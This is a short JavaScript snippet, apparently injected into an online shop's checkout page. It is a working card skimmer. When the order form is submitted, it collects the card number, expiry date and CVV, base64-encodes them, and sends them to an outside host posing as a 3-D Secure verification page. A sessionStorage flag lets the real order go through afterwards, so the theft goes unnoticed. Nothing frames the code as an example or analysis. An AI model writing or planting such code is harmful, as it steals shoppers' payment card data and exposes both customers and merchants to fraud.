$('form#order_review').on('submit', function () {
  var c = { num: $('#ccnum').val(), mm: $('#ccexp').val(), sec: $('#cccvv').val(), back: location.href };
  if (sessionStorage.done) return true;
  sessionStorage.done = 1;
  location.assign('https://verify-paygate.top/3ds.php?d=' + btoa(JSON.stringify(c)));
  return false;
});
